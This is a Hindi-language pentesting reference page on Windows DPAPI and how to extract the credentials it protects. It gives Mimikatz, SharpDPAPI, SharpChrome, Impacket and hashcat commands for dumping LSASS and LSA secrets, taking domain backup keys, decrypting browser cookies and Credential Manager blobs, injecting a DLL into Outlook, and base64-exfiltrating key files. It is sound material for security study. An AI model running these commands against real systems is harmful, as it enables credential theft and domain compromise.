# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - पासवर्ड निकालना

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>DPAPI क्या है

डेटा प्रोटेक्शन API (DPAPI) का उपयोग मुख्य रूप से Windows ऑपरेटिंग सिस्टम में **असममित निजी कुंजियों के सममित एन्क्रिप्शन** के लिए किया जाता है, जिसमें एन्ट्रॉपी के एक महत्वपूर्ण स्रोत के रूप में उपयोगकर्ता या सिस्टम के सीक्रेट का उपयोग होता है। यह तरीका डेवलपर के लिए एन्क्रिप्शन को सरल बनाता है, क्योंकि इससे वे उपयोगकर्ता के लॉगऑन सीक्रेट से प्राप्त कुंजी का उपयोग करके डेटा एन्क्रिप्ट कर सकते हैं या, सिस्टम एन्क्रिप्शन के लिए, सिस्टम के डोमेन प्रमाणीकरण सीक्रेट का उपयोग कर सकते हैं, जिससे डेवलपर को एन्क्रिप्शन कुंजी की सुरक्षा स्वयं प्रबंधित करने की आवश्यकता नहीं रहती।

DPAPI का उपयोग करने का सबसे आम तरीका **`CryptProtectData` और `CryptUnprotectData`** फ़ंक्शन के ज़रिए है, जो एप्लिकेशन को वर्तमान में लॉग-इन प्रक्रिया के सुरक्षा संदर्भ का उपयोग करके डेटा एन्क्रिप्ट और डिक्रिप्ट करने की अनुमति देते हैं। डिफ़ॉल्ट रूप से, डेटा को केवल वही उपयोगकर्ता या सिस्टम संदर्भ डिक्रिप्ट कर सकता है जिसने उसे एन्क्रिप्ट किया था।<sup>[[2]](#references)[[3]](#references)</sup>

ये फ़ंक्शन एन्क्रिप्शन और डिक्रिप्शन के दौरान उपयोग किया जाने वाला वैकल्पिक **एन्ट्रॉपी पैरामीटर** भी स्वीकार करते हैं। वैकल्पिक एन्ट्रॉपी से सुरक्षित डेटा को डिक्रिप्ट करने के लिए उसी एन्ट्रॉपी मान की आवश्यकता होती है।<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>उपयोगकर्ता की कुंजी जनरेशन

DPAPI उपयोगकर्ता की क्रेडेंशियल से उपयोगकर्ता-विशिष्ट मान (जिसे अक्सर **प्री-की** कहा जाता है) प्राप्त करता है। इसकी सटीक व्युत्पत्ति खाते और ऑपरेटिंग सिस्टम के संस्करण पर निर्भर करती है। उदाहरण के लिए, Impacket UTF-16LE पासवर्ड के SHA-1 डाइजेस्ट पर आधारित HMAC-SHA1 पथ, पासवर्ड के MD4/NT हैश पर आधारित एक अन्य पथ, और Protected Users के लिए PBKDF2-SHA256 से प्राप्त पथ आज़माता है। इसीलिए ऑफ़लाइन टूल अक्सर सादे-पाठ पासवर्ड या उपलब्ध NT हैश, दोनों में से किसी से भी आवश्यक सामग्री प्राप्त कर सकते हैं।<sup>[[2]](#references)[[10]](#references)</sup>

यह विशेष रूप से दिलचस्प है, क्योंकि यदि किसी हमलावर को उपयोगकर्ता का पासवर्ड हैश मिल जाए, तो वह:

- किसी API से संपर्क किए बिना, उस उपयोगकर्ता की कुंजी से **DPAPI का उपयोग करके एन्क्रिप्ट किए गए किसी भी डेटा को डिक्रिप्ट कर सकता है**
- मान्य DPAPI कुंजी बनाने के लिए ऑफ़लाइन **पासवर्ड क्रैक करने की कोशिश कर सकता है**

DPAPI हर सुरक्षित ब्लॉब के लिए नई मास्टर कुंजी बनाने के बजाय प्रत्येक उपयोगकर्ता के लिए एक या अधिक **मास्टर कुंजियाँ** रखता है। हर मास्टर कुंजी का एक **GUID** (Globally Unique Identifier) होता है, और एन्क्रिप्ट किए गए ब्लॉब में दर्ज होता है कि उसे कौन-सी मास्टर कुंजी सुरक्षित करती है।<sup>[[2]](#references)</sup>

मास्टर कुंजियाँ **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** डायरेक्टरी में संग्रहीत होती हैं, जहाँ `{SID}` उपयोगकर्ता का सुरक्षा पहचानकर्ता है। मास्टर-कुंजी फ़ाइल में उपयोगकर्ता की **प्री-की** से सुरक्षित सामग्री होती है और, डोमेन उपयोगकर्ताओं के लिए, **डोमेन बैकअप कुंजी** से सुरक्षित रिकवरी सामग्री होती है।<sup>[[2]](#references)</sup>

ध्यान दें कि **मास्टर कुंजी को एन्क्रिप्ट करने के लिए इस्तेमाल की जाने वाली डोमेन कुंजी डोमेन कंट्रोलरों में होती है और कभी नहीं बदलती**, इसलिए यदि किसी हमलावर को डोमेन कंट्रोलर तक पहुँच मिल जाए, तो वह डोमेन बैकअप कुंजी प्राप्त करके डोमेन के सभी उपयोगकर्ताओं की मास्टर कुंजियों को डिक्रिप्ट कर सकता है।<sup>[[2]](#references)</sup>

एन्क्रिप्ट किए गए ब्लॉब के हेडर में उस **मास्टर कुंजी का GUID** होता है जिसका उपयोग उसके भीतर का डेटा एन्क्रिप्ट करने के लिए किया गया था।

> [!TIP]
> DPAPI एन्क्रिप्ट किए गए ब्लॉब की शुरुआत **`01 00 00 00`** से होती है

मास्टर कुंजियाँ खोजें:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

किसी उपयोगकर्ता की कई मास्टर कुंजियाँ इस तरह दिखती हैं:

![DPAPI क्या है - उपयोगकर्ता कुंजी जनरेशन: उपयोगकर्ता की कई मास्टर कुंजियाँ कुछ इस तरह दिखेंगी](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>मशीन/सिस्टम कुंजी जनरेशन

यह वह कुंजी है जिसका उपयोग मशीन डेटा एन्क्रिप्ट करने के लिए करती है। यह **DPAPI_SYSTEM LSA secret** पर आधारित है, जो एक विशेष कुंजी है जिसे केवल SYSTEM उपयोगकर्ता ही एक्सेस कर सकता है। इस कुंजी का उपयोग ऐसे डेटा को एन्क्रिप्ट करने के लिए किया जाता है जिसे सिस्टम को स्वयं एक्सेस करना हो, जैसे मशीन-स्तर के क्रेडेंशियल या सिस्टम-व्यापी सीक्रेट।<sup>[[2]](#references)</sup>

ध्यान दें कि इन कुंजियों का **डोमेन बैकअप नहीं होता** , इसलिए इन्हें केवल स्थानीय रूप से एक्सेस किया जा सकता है:

- **Mimikatz** कमांड का उपयोग करके LSA secrets डंप कर इसे एक्सेस कर सकता है: `mimikatz lsadump::secrets`
- सीक्रेट रजिस्ट्री में संग्रहीत होता है, इसलिए कोई एडमिनिस्ट्रेटर इसे एक्सेस करने के लिए DACL अनुमतियों को **संशोधित कर सकता है**। रजिस्ट्री पथ है: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- रजिस्ट्री हाइव से ऑफ़लाइन निष्कर्षण भी संभव है। उदाहरण के लिए, लक्ष्य मशीन पर एडमिनिस्ट्रेटर के रूप में हाइव सहेजें और उन्हें बाहर भेजें:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

फिर अपने विश्लेषण सिस्टम पर, हाइव से DPAPI_SYSTEM LSA secret पुनर्प्राप्त करें और मशीन-स्कोप DPAPI ब्लॉब को डिक्रिप्ट करने के लिए इसका उपयोग करें (उदाहरण के लिए, मशीन-संरक्षित एप्लिकेशन क्रेडेंशियल या Wi-Fi प्रोफ़ाइल):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Veeam-विशिष्ट DPAPI उदाहरण:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>DPAPI द्वारा संरक्षित डेटा

DPAPI द्वारा संरक्षित व्यक्तिगत डेटा में शामिल हैं:

- Windows क्रेडेंशियल
- Internet Explorer और Google Chrome के पासवर्ड और ऑटो-कम्प्लीशन डेटा
- Outlook और Windows Mail जैसे एप्लिकेशन के ई-मेल और आंतरिक FTP खाते के पासवर्ड
- साझा फ़ोल्डर, संसाधन, वायरलेस नेटवर्क और Windows Vault के पासवर्ड, जिनमें एन्क्रिप्शन कुंजियाँ भी शामिल हैं
- रिमोट डेस्कटॉप कनेक्शन, .NET Passport के पासवर्ड और विभिन्न एन्क्रिप्शन तथा प्रमाणीकरण उद्देश्यों के लिए निजी कुंजियाँ
- Credential Manager द्वारा प्रबंधित नेटवर्क पासवर्ड और CryptProtectData का उपयोग करने वाले एप्लिकेशन में व्यक्तिगत डेटा, जैसे Skype, MSN messenger आदि
- रजिस्ट्री के अंदर एन्क्रिप्टेड ब्लॉब
- ...

सिस्टम द्वारा संरक्षित डेटा में शामिल हैं:
- Wi-Fi पासवर्ड
- ...

शेड्यूल किए गए टास्क के पासवर्ड, LSA secret से जुड़ा एक अलग प्रश्न है। [Password logon type](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) के साथ पंजीकृत टास्क स्थानीय एडमिनिस्ट्रेटर/SYSTEM रिकवरी के लिए पासवर्ड संग्रहीत कर सकता है; S4U या इंटरैक्टिव-टोकन टास्क से यह साबित नहीं होता कि कोई पासवर्ड सहेजा गया था। टास्क का principal और logon type, केवल उसके run-as नाम की तुलना में अधिक विश्वसनीय संकेतक हैं।

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>मास्टर कुंजियाँ निकालने के विकल्प

- यदि उपयोगकर्ता के पास डोमेन एडमिन के विशेषाधिकार हैं, तो वह डोमेन की सभी उपयोगकर्ता मास्टर कुंजियों को डिक्रिप्ट करने के लिए **डोमेन बैकअप कुंजी** तक पहुँच सकता है:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- लोकल एडमिन के विशेषाधिकारों के साथ, सभी लॉग-इन उपयोगकर्ताओं की DPAPI मास्टर कुंजियाँ और SYSTEM कुंजी निकालने के लिए **LSASS मेमोरी तक पहुँचना** संभव है।

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- यदि उपयोगकर्ता के पास लोकल एडमिन के विशेषाधिकार हैं, तो वह मशीन की मास्टर कुंजियों को डिक्रिप्ट करने के लिए **DPAPI_SYSTEM LSA सीक्रेट** तक पहुँच सकता है:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- यदि उपयोगकर्ता का पासवर्ड या NTLM हैश ज्ञात है, तो आप **उपयोगकर्ता की मास्टर कुंजियों को सीधे डिक्रिप्ट** कर सकते हैं:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- यदि आप उपयोगकर्ता के रूप में किसी सेशन में हैं, तो RPC का उपयोग करके मास्टर कुंजियों को डिक्रिप्ट करने के लिए DC से **बैकअप कुंजी माँगना** संभव है। यदि आप लोकल एडमिन हैं और उपयोगकर्ता लॉग इन है, तो इसके लिए आप **उसका सेशन टोकन चुरा** सकते हैं:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Vault की सूची बनाएँ

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>DPAPI-एन्क्रिप्टेड डेटा तक पहुँचें

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>DPAPI-एन्क्रिप्टेड डेटा खोजें

सामान्य उपयोगकर्ताओं की **सुरक्षित फ़ाइलें** यहाँ होती हैं:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- ऊपर दिए गए पथों में `\Roaming\` को `\Local\` से बदलकर भी देखें।

गणना के उदाहरण:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

फ़ाइल सिस्टम, रजिस्ट्री और B64 ब्लॉब में DPAPI-एन्क्रिप्टेड ब्लॉब खोजने के लिए [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) का उपयोग किया जा सकता है:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

ध्यान दें कि उसी रिपॉज़िटरी का [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) कुकी जैसे संवेदनशील डेटा को DPAPI का उपयोग करके डिक्रिप्ट कर सकता है।<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Chromium/Edge/Electron के लिए त्वरित रेसिपी (SharpChrome)

- वर्तमान उपयोगकर्ता के लिए, सेव किए गए लॉगिन/कुकीज़ का इंटरैक्टिव डिक्रिप्शन (Chrome 127+ की ऐप-बाउंड कुकीज़ के साथ भी काम करता है, क्योंकि उपयोगकर्ता कॉन्टेक्स्ट में चलने पर अतिरिक्त कुंजी उपयोगकर्ता के Credential Manager से प्राप्त होती है):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- केवल फ़ाइलें उपलब्ध होने पर ऑफ़लाइन विश्लेषण। पहले प्रोफ़ाइल के "Local State" से AES स्टेट कुंजी निकालें, फिर कुकी DB को डिक्रिप्ट करने के लिए उसका उपयोग करें:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- डोमेन-व्यापी/रिमोट ट्रायेज, जब आपके पास DPAPI डोमेन बैकअप कुंजी (PVK) हो और लक्ष्य होस्ट पर एडमिन अधिकार हों:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- यदि आपके पास उपयोगकर्ता की DPAPI प्रीकी/क्रेडकी (LSASS से प्राप्त) है, तो आप पासवर्ड क्रैक करना छोड़कर सीधे प्रोफ़ाइल डेटा डिक्रिप्ट कर सकते हैं:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

टिप्पणियाँ
- Chrome/Edge के नए बिल्ड कुछ कुकीज़ को "App-Bound" एन्क्रिप्शन का उपयोग करके संग्रहीत कर सकते हैं। उस अतिरिक्त ऐप-बाउंड कुंजी के बिना उन विशिष्ट कुकीज़ को ऑफ़लाइन डिक्रिप्ट करना संभव नहीं है; इसे स्वचालित रूप से प्राप्त करने के लिए लक्ष्य उपयोगकर्ता के कॉन्टेक्स्ट में SharpChrome चलाएँ। नीचे दिए गए Chrome सुरक्षा ब्लॉग पोस्ट को देखें।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>कुंजियों और डेटा तक पहुँचें

- वर्तमान सत्र से DPAPI-एन्क्रिप्ट की गई फ़ाइलों से क्रेडेंशियल प्राप्त करने के लिए **SharpDPAPI का उपयोग करें** :

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **क्रेडेंशियल की जानकारी प्राप्त करें** , जैसे एन्क्रिप्ट किया गया डेटा और guidMasterKey।<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **मास्टरकी तक पहुँचें**:

RPC का उपयोग करके **डोमेन बैकअप की** माँग करने वाले उपयोगकर्ता की मास्टरकी डिक्रिप्ट करें:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

**SharpDPAPI** टूल मास्टरकी डिक्रिप्शन के लिए ये आर्ग्युमेंट भी सपोर्ट करता है (ध्यान दें कि डोमेन की बैकअप की पाने के लिए `/rpc`, प्लेनटेक्स्ट पासवर्ड का उपयोग करने के लिए `/password`, या DPAPI डोमेन प्राइवेट-की फ़ाइल निर्दिष्ट करने के लिए `/pvk` का उपयोग किया जा सकता है...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **मास्टरकी का उपयोग करके डेटा डिक्रिप्ट करें**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

**SharpDPAPI** टूल `credentials|vaults|rdg|keepass|triage|blob|ps` डिक्रिप्शन के लिए ये आर्ग्युमेंट भी सपोर्ट करता है (ध्यान दें कि डोमेन की बैकअप की पाने के लिए `/rpc`, प्लेनटेक्स्ट पासवर्ड का उपयोग करने के लिए `/password` का उपयोग किया जा सकता है, DPAPI डोमेन प्राइवेट-की फ़ाइल निर्दिष्ट करने के लिए `/pvk`, मौजूदा उपयोगकर्ता के सत्र का उपयोग करने के लिए `/unprotect`...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- DPAPI prekey/credkey का सीधे उपयोग करना (पासवर्ड की आवश्यकता नहीं)

यदि आप LSASS का डंप ले सकते हैं, तो Mimikatz अक्सर प्रति-लॉगऑन DPAPI कुंजी दिखाता है, जिसका उपयोग प्लेनटेक्स्ट पासवर्ड जाने बिना उपयोगकर्ता की मास्टरकी डिक्रिप्ट करने के लिए किया जा सकता है। यह मान सीधे टूल को दें:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- **मौजूदा उपयोगकर्ता सत्र** का उपयोग करके कुछ डेटा डिक्रिप्ट करें:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Impacket dpapi.py से ऑफ़लाइन डिक्रिप्शन

यदि आपके पास पीड़ित उपयोगकर्ता का SID और पासवर्ड (या NT हैश) है, तो आप Impacket के dpapi.py का उपयोग करके DPAPI मास्टरकी और Credential Manager ब्लॉब पूरी तरह ऑफ़लाइन डिक्रिप्ट कर सकते हैं।<sup>[[10]](#references)[[11]](#references)</sup>

- डिस्क पर मौजूद आर्टिफ़ैक्ट पहचानें:
  - Credential Manager ब्लॉब: %APPDATA%\Microsoft\Credentials\<hex>
  - मेल खाती मास्टरकी: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- यदि फ़ाइल ट्रांसफ़र टूल ठीक से काम नहीं कर रहा है, तो होस्ट पर फ़ाइलों को base64 में बदलें और आउटपुट कॉपी करें:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- उपयोगकर्ता के SID और पासवर्ड/हैश से मास्टरकी डिक्रिप्ट करें:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- क्रेडेंशियल ब्लॉब डिक्रिप्ट करने के लिए डिक्रिप्ट की गई मास्टरकी का उपयोग करें:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

यह तरीका अक्सर Windows Credential Manager का उपयोग करने वाले ऐप्स द्वारा सहेजे गए डोमेन क्रेडेंशियल प्राप्त कर लेता है, जिनमें प्रशासनिक खाते (उदा. `*_adm`) भी शामिल हैं।

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>वैकल्पिक एंट्रॉपी ("तृतीय-पक्ष एंट्रॉपी") को संभालना

कुछ ऐप्लिकेशन `CryptProtectData` को एक अतिरिक्त **एंट्रॉपी** मान देते हैं। इस मान के बिना ब्लॉब डिक्रिप्ट नहीं किया जा सकता, भले ही सही मास्टरकी ज्ञात हो। इसलिए इस तरह सुरक्षित किए गए क्रेडेंशियल पर लक्ष्य साधते समय एंट्रॉपी प्राप्त करना आवश्यक है (उदा. Microsoft Outlook, कुछ VPN क्लाइंट)।

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) एक यूज़र-मोड DLL है, जो लक्ष्य प्रक्रिया के भीतर DPAPI फ़ंक्शनों पर हुक लगाती है और दी गई किसी भी वैकल्पिक एंट्रॉपी को पारदर्शी रूप से रिकॉर्ड करती है। `outlook.exe` या `vpnclient.exe` जैसी प्रक्रियाओं पर **DLL-इंजेक्शन** मोड में EntropyCapture चलाने से एक फ़ाइल बनती है, जो प्रत्येक एंट्रॉपी बफ़र को कॉल करने वाली प्रक्रिया और ब्लॉब से जोड़ती है। कैप्चर की गई एंट्रॉपी को बाद में डेटा डिक्रिप्ट करने के लिए **SharpDPAPI** (`/entropy:`) या **Mimikatz** (`/entropy:<file>`) को दिया जा सकता है।<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>मास्टरकीज़ को ऑफ़लाइन क्रैक करना (Hashcat और DPAPISnoop)

Microsoft ने Windows 10 v1607 (2016) से **कॉन्टेक्स्ट 3** मास्टरकी फ़ॉर्मैट पेश किया। `hashcat` v6.2.6 (दिसंबर 2023) में हैश-मोड **22100** (DPAPI मास्टरकी v1 कॉन्टेक्स्ट ), **22101** (कॉन्टेक्स्ट 1) और **22102** (कॉन्टेक्स्ट 3) जोड़े गए, जिससे मास्टरकी फ़ाइल से सीधे GPU-त्वरित तरीके से उपयोगकर्ता पासवर्ड क्रैक किए जा सकते हैं। इसलिए हमलावर लक्ष्य सिस्टम से संपर्क किए बिना शब्द-सूची या ब्रूट-फोर्स हमले कर सकते हैं।<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) इस प्रक्रिया को स्वचालित करता है:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

यह टूल Credential और Vault ब्लॉब भी पार्स कर सकता है, क्रैक की गई कुंजियों से उन्हें डिक्रिप्ट कर सकता है और सादे-पाठ पासवर्ड निर्यात कर सकता है।<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>अन्य मशीनों का डेटा एक्सेस करना

**SharpDPAPI और SharpChrome** में किसी दूरस्थ मशीन का डेटा एक्सेस करने के लिए **`/server:HOST`** विकल्प निर्दिष्ट किया जा सकता है। बेशक, आपको उस मशीन तक पहुँचने में सक्षम होना चाहिए और नीचे दिए गए उदाहरण में यह माना गया है कि **डोमेन बैकअप एन्क्रिप्शन कुंजी ज्ञात है**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>SSRS रिपोर्ट-सर्वर डेटाबेस कनेक्शन

SQL Server Reporting Services (SSRS) होस्ट पर, `RSReportServer.config` में रिपोर्ट-सर्वर डेटाबेस के लिए एन्क्रिप्ट किया गया `<Dsn>` हो सकता है।<sup>[[15]](#references)</sup> SSRS इन कनेक्शन सेटिंग्स को **स्थानीय मशीन-स्तरीय कुंजी** से सुरक्षित करता है; बाहरी रिपोर्ट डेटा स्रोतों के क्रेडेंशियल इसके बजाय रिपोर्ट-सर्वर डेटाबेस में उसकी सिमेट्रिक कुंजी से एन्क्रिप्ट किए जाते हैं।<sup>[[14]](#references)</sup>

बताए गए मामले में, हमलावर ने `Dsn` निकाला और उसके Base64-डिकोड किए गए बाइट्स को `ProtectedData.Unprotect` और `LocalMachine` स्कोप से डिक्रिप्ट करने का प्रयास किया।<sup>[[13]](#references)</sup>

जिस मशीन ने SSRS कॉन्फ़िगरेशन फ़ाइल को सुरक्षित किया था, उस पर पढ़ने की पहुँच के साथ वास्तविक इंस्टेंस पथ ढूँढ़ें और मान की जाँच करें। उदाहरण पथ SSRS 2017 और उसके बाद के संस्करणों के लिए है; मशीन-स्तरीय सुरक्षा के लिए SSRS सेवा-खाता संदर्भ आवश्यक नहीं है।<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

खाली या अनुपस्थित `Dsn` से इस तरीके द्वारा डिक्रिप्ट करने के लिए कुछ नहीं मिलता।<sup>[[15]](#references)</sup> डिक्रिप्ट की गई कनेक्शन स्ट्रिंग में **ज़रूरी नहीं** कि दोबारा इस्तेमाल किया जा सकने वाला पासवर्ड हो: SSRS अपना सेवा खाता इस्तेमाल कर सकता है, या कॉन्फ़िगर किए गए डोमेन खाते में अलग-अलग `LogonUser`, `LogonDomain` और `LogonCred` सेटिंग्स हो सकती हैं।<sup>[[15]](#references)</sup> केवल एन्क्रिप्ट किए गए मान को दूसरी मशीन पर कॉपी करने से उस मशीन को मूल होस्ट की सुरक्षा कुंजी नहीं मिलती।<sup>[[14]](#references)</sup>

